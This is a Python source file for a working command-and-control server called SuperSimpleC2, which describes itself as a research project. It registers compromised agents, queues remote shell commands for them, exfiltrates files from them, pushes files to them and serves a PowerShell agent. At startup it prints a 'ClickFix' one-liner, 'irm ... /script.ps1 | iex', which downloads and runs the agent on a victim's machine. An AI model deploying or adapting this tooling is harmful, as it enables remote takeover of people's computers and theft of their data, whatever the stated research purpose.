#!/usr/bin/env python3
"""
SuperSimpleC2 Server - Research Project
A minimal C2 server for authorized security research and detection testing.

Usage:
    python3 server.py --port 8443

Operator commands (interactive CLI after startup):
    agents                          List registered agents
    use <id>                        Select an agent
    exec <command>                  Run a command on the selected agent
    download <agent_path> [save_as] Exfiltrate a file FROM the agent to server CWD
    upload <server_file> [agent_dest] Send a file TO the agent from server
    results                         View task results from selected agent
    back                            Deselect current agent
    exit                            Shut down the server
"""

import http.server
import json
import os
import threading
import time
import uuid
import socket
import argparse
import base64
import shlex
from urllib.parse import unquote, urlparse

# ---------------------------------------------------------------------------
# Global state
# ---------------------------------------------------------------------------
_agents_lock = threading.Lock()
_agents = {}          # agent_id -> agent dict

_pending_uploads_lock = threading.Lock()
_pending_uploads = {}   # task_id -> upload metadata (for upload: server->agent)

_pending_downloads_lock = threading.Lock()
_pending_downloads = {}  # task_id -> save path on server (for download: agent->server)

_script_path = None


# ---------------------------------------------------------------------------
# HTTP handler
# ---------------------------------------------------------------------------
class C2Handler(http.server.BaseHTTPRequestHandler):
    """Handles all HTTP requests from agents and operator."""

    def log_message(self, fmt, *args):
        pass

    def _send_json(self, code, data):
        body = json.dumps(data).encode()
        self.send_response(code)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def _send_text(self, code, text):
        body = text.encode()
        self.send_response(code)
        self.send_header("Content-Type", "text/plain; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    # --- GET ---------------------------------------------------------------
    def do_GET(self):
        path = urlparse(self.path).path

        # Serve the agent script (with server URL injected)
        if path == "/script.ps1":
            try:
                with open(_script_path, "r") as f:
                    content = f.read()
                host = self.headers.get("Host", "localhost")
                content = content.replace("__SERVER_URL__", f"http://{host}")
                self._send_text(200, content)
                print(f"\r[*] Script served to {self.client_address[0]}          ")
            except Exception as e:
                self._send_json(500, {"error": str(e)})
            return

        # Poll for tasks
        if path.startswith("/api/tasks/"):
            agent_id = path.rsplit("/", 1)[-1]
            with _agents_lock:
                if agent_id not in _agents:
                    self._send_json(404, {"error": "unknown agent"})
                    return
                agent = _agents[agent_id]
                agent["last_seen"] = time.time()
                tasks = agent["tasks"]
                agent["tasks"] = []
            self._send_json(200, {"tasks": tasks})
            return

        # Agent fetches a file from the server (upload: server -> agent)
        if path.startswith("/api/serve_file/"):
            parts = path.split("/")
            # /api/serve_file/{agent_id}/{task_id}/{filename}
            if len(parts) >= 6:
                agent_id, task_id, filename = parts[3], parts[4], unquote(parts[5])
                with _pending_uploads_lock:
                    upload = _pending_uploads.get(task_id)
                    if upload and upload["agent_id"] == agent_id:
                        _pending_uploads.pop(task_id, None)
                    else:
                        upload = None
                if upload is None or not os.path.isfile(upload["path"]):
                    self._send_json(404, {"error": "file not found"})
                    return
                with open(upload["path"], "rb") as f:
                    data = f.read()
                b64 = base64.b64encode(data).decode()
                self._send_json(200, {"filename": filename, "data": b64})
            else:
                self._send_json(400, {"error": "bad request"})
            return

        # List agents
        if path == "/api/agents":
            with _agents_lock:
                out = []
                for aid, a in _agents.items():
                    out.append({
                        "id": aid,
                        "hostname": a.get("hostname"),
                        "ip": a.get("ip"),
                        "user": a.get("user"),
                        "os": a.get("os"),
                        "last_seen": a.get("last_seen"),
                    })
            self._send_json(200, {"agents": out})
            return

        self._send_json(404, {"error": "not found"})

    # --- POST --------------------------------------------------------------
    def do_POST(self):
        path = urlparse(self.path).path
        length = int(self.headers.get("Content-Length", 0))
        raw = self.rfile.read(length) if length else b""

        # Agent registration
        if path == "/api/register":
            try:
                data = json.loads(raw)
                agent_id = uuid.uuid4().hex[:8]
                with _agents_lock:
                    _agents[agent_id] = {
                        "hostname": data.get("hostname", "unknown"),
                        "ip": self.client_address[0],
                        "user": data.get("user", "unknown"),
                        "os": data.get("os", "unknown"),
                        "last_seen": time.time(),
                        "tasks": [],
                        "results": [],
                    }
                print(
                    f"\r[+] New agent: {agent_id}  "
                    f"({data.get('hostname', '?')}\\{data.get('user', '?')} "
                    f"@ {self.client_address[0]})          "
                )
                self._send_json(200, {"id": agent_id})
            except Exception as e:
                self._send_json(400, {"error": str(e)})
            return

        # Agent submits task results
        if path.startswith("/api/results/"):
            agent_id = path.rsplit("/", 1)[-1]
            try:
                data = json.loads(raw)
                with _agents_lock:
                    if agent_id not in _agents:
                        self._send_json(404, {"error": "unknown agent"})
                        return
                    _agents[agent_id]["results"].append(data)
                    _agents[agent_id]["last_seen"] = time.time()
                tid = data.get("task_id", "?")
                result = data.get("result", "")
                print(f"\r[*] Result from {agent_id} (task {tid}):")
                print(result, end="" if result.endswith("\n") else "\n")
                self._send_json(200, {"status": "ok"})
            except Exception as e:
                self._send_json(400, {"error": str(e)})
            return

        # Agent sends a file to the server (download: agent -> server)
        if path.startswith("/api/submit_file/"):
            agent_id = path.rsplit("/", 1)[-1]
            try:
                data = json.loads(raw)
                task_id = data.get("task_id", "")
                filename = data.get("filename", "unknown")
                file_data = base64.b64decode(data.get("data", ""))

                # Determine save path
                save_path = None
                with _pending_downloads_lock:
                    if task_id in _pending_downloads:
                        save_path = _pending_downloads.pop(task_id)

                if save_path is None:
                    save_path = os.path.join(os.getcwd(), filename)

                with open(save_path, "wb") as f:
                    f.write(file_data)

                with _agents_lock:
                    if agent_id in _agents:
                        _agents[agent_id]["last_seen"] = time.time()

                print(
                    f"\r[+] File from {agent_id}: {os.path.basename(save_path)} "
                    f"({len(file_data)} bytes) -> {save_path}          "
                )
                self._send_json(200, {"status": "ok"})
            except Exception as e:
                self._send_json(400, {"error": str(e)})
            return

        self._send_json(404, {"error": "not found"})


# ---------------------------------------------------------------------------
# Operator CLI
# ---------------------------------------------------------------------------
def operator_cli():
    """Interactive operator console."""
    current = None

    print("\n" + "=" * 60)
    print("  SuperSimpleC2 - Operator Console")
    print("  Type 'help' for available commands")
    print("=" * 60)

    while True:
        try:
            prompt = f"\n[c2:{current}]> " if current else "\n[c2]> "
            line = input(prompt).strip()
            if not line:
                continue

            raw_parts = line.split(maxsplit=1)
            cmd = raw_parts[0].lower()

            if cmd == "help":
                print(
                    """
  agents                               List all registered agents
  use <id>                             Select an agent to interact with
  exec <command>                       Execute a shell command on the agent
  download <agent_path> [save_as]      Pull a file FROM the agent to server CWD
  upload <server_file> [agent_dest]    Push a file TO the agent from server
  results                              View task results from selected agent
  back                                 Deselect current agent
  exit                                 Shut down the server"""
                )

            elif cmd == "agents":
                with _agents_lock:
                    if not _agents:
                        print("No agents registered.")
                    else:
                        now = time.time()
                        print(
                            f"\n{'ID':<10} {'Hostname':<20} "
                            f"{'IP':<16} {'User':<16} {'Age'}"
                        )
                        print("-" * 80)
                        for aid, a in _agents.items():
                            age = int(now - a["last_seen"])
                            print(
                                f"{aid:<10} {a['hostname']:<20} "
                                f"{a['ip']:<16} {a['user']:<16} {age}s ago"
                            )

            elif cmd == "use":
                try:
                    parts = shlex.split(line)
                except ValueError as e:
                    print(f"Parse error: {e}")
                    continue
                if len(parts) < 2:
                    print("Usage: use <id>")
                    continue
                aid = parts[1]
                with _agents_lock:
                    if aid in _agents:
                        current = aid
                        a = _agents[aid]
                        print(
                            f"Selected agent {aid}: "
                            f"{a['hostname']}\\{a['user']} @ {a['ip']}"
                        )
                    else:
                        print(f"Agent {aid} not found.")

            elif cmd == "back":
                current = None

            elif cmd == "exec":
                if not current:
                    print("Select an agent first: use <id>")
                    continue
                command = raw_parts[1].strip() if len(raw_parts) > 1 else ""
                if not command:
                    print("Usage: exec <command>")
                    continue
                tid = uuid.uuid4().hex[:8]
                with _agents_lock:
                    _agents[current]["tasks"].append(
                        {"id": tid, "type": "exec", "command": command}
                    )
                print(f"Task {tid} queued (exec: {command})")

            # download: agent -> server (exfiltrate)
            elif cmd == "download":
                if not current:
                    print("Select an agent first: use <id>")
                    continue
                try:
                    parts = shlex.split(line)
                except ValueError as e:
                    print(f"Parse error: {e}")
                    continue
                if len(parts) < 2:
                    print("Usage: download <path_on_agent> [save_as]")
                    continue
                agent_path = parts[1]
                save_as = parts[2] if len(parts) >= 3 else os.path.basename(agent_path)
                if not os.path.isabs(save_as):
                    save_as = os.path.join(os.getcwd(), save_as)
                tid = uuid.uuid4().hex[:8]
                with _pending_downloads_lock:
                    _pending_downloads[tid] = save_as
                with _agents_lock:
                    _agents[current]["tasks"].append(
                        {"id": tid, "type": "download", "path": agent_path}
                    )
                print(f"Task {tid} queued (download: {agent_path} -> {save_as})")

            # upload: server -> agent (push)
            elif cmd == "upload":
                if not current:
                    print("Select an agent first: use <id>")
                    continue
                try:
                    parts = shlex.split(line)
                except ValueError as e:
                    print(f"Parse error: {e}")
                    continue
                if len(parts) < 2:
                    print("Usage: upload <server_file> [agent_dest]")
                    continue
                server_file = parts[1]
                if not os.path.isabs(server_file):
                    server_file = os.path.join(os.getcwd(), server_file)
                if not os.path.isfile(server_file):
                    print(f"File not found: {server_file}")
                    continue
                filename = os.path.basename(server_file)
                agent_dest = parts[2] if len(parts) >= 3 else filename
                tid = uuid.uuid4().hex[:8]
                with _pending_uploads_lock:
                    _pending_uploads[tid] = {
                        "agent_id": current,
                        "path": server_file,
                    }
                with _agents_lock:
                    _agents[current]["tasks"].append(
                        {"id": tid, "type": "upload", "filename": filename,
                         "path": agent_dest}
                    )
                print(f"Task {tid} queued (upload: {server_file} -> {agent_dest})")

            elif cmd == "results":
                if not current:
                    print("Select an agent first: use <id>")
                    continue
                with _agents_lock:
                    results = _agents[current]["results"]
                    if not results:
                        print("No results yet.")
                    else:
                        for r in results:
                            tid = r.get("task_id", "?")
                            rtype = r.get("type", "?")
                            result = r.get("result", "")
                            print(f"\n--- Task {tid} ({rtype}) ---")
                            print(result)
                        _agents[current]["results"] = []

            elif cmd in ("exit", "quit"):
                print("Shutting down server...")
                os._exit(0)

            else:
                print(f"Unknown command: {cmd}. Type 'help'.")

        except EOFError:
            print("\nShutting down server...")
            os._exit(0)
        except KeyboardInterrupt:
            print("  (press Ctrl+C again or type 'exit' to quit)")
        except Exception as e:
            print(f"Error: {e}")


# ---------------------------------------------------------------------------
# Main
# ---------------------------------------------------------------------------
def main():
    global _script_path

    parser = argparse.ArgumentParser(description="SuperSimpleC2 Server")
    parser.add_argument("--host", default="0.0.0.0", help="Bind address")
    parser.add_argument("--port", type=int, default=8443, help="Listen port")
    parser.add_argument(
        "--script",
        default=None,
        help="Path to agent script (default: ./script.ps1)",
    )
    args = parser.parse_args()

    base_dir = os.path.dirname(os.path.abspath(__file__))
    _script_path = args.script or os.path.join(base_dir, "script.ps1")
    if not os.path.isfile(_script_path):
        print(f"[!] Agent script not found at {_script_path}")
        return

    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        local_ip = s.getsockname()[0]
        s.close()
    except Exception:
        local_ip = "127.0.0.1"

    httpd = http.server.HTTPServer((args.host, args.port), C2Handler)

    print(f"\n[+] SuperSimpleC2 server listening on {args.host}:{args.port}")
    print(f"[+] Working directory: {os.getcwd()}")
    print(f"[+] Agent script: {_script_path}")
    print(f"\n[+] ClickFix deployment command:")
    print(f"    irm http://{local_ip}:{args.port}/script.ps1 | iex")

    t = threading.Thread(target=httpd.serve_forever, daemon=True)
    t.start()

    operator_cli()


if __name__ == "__main__":
    main()
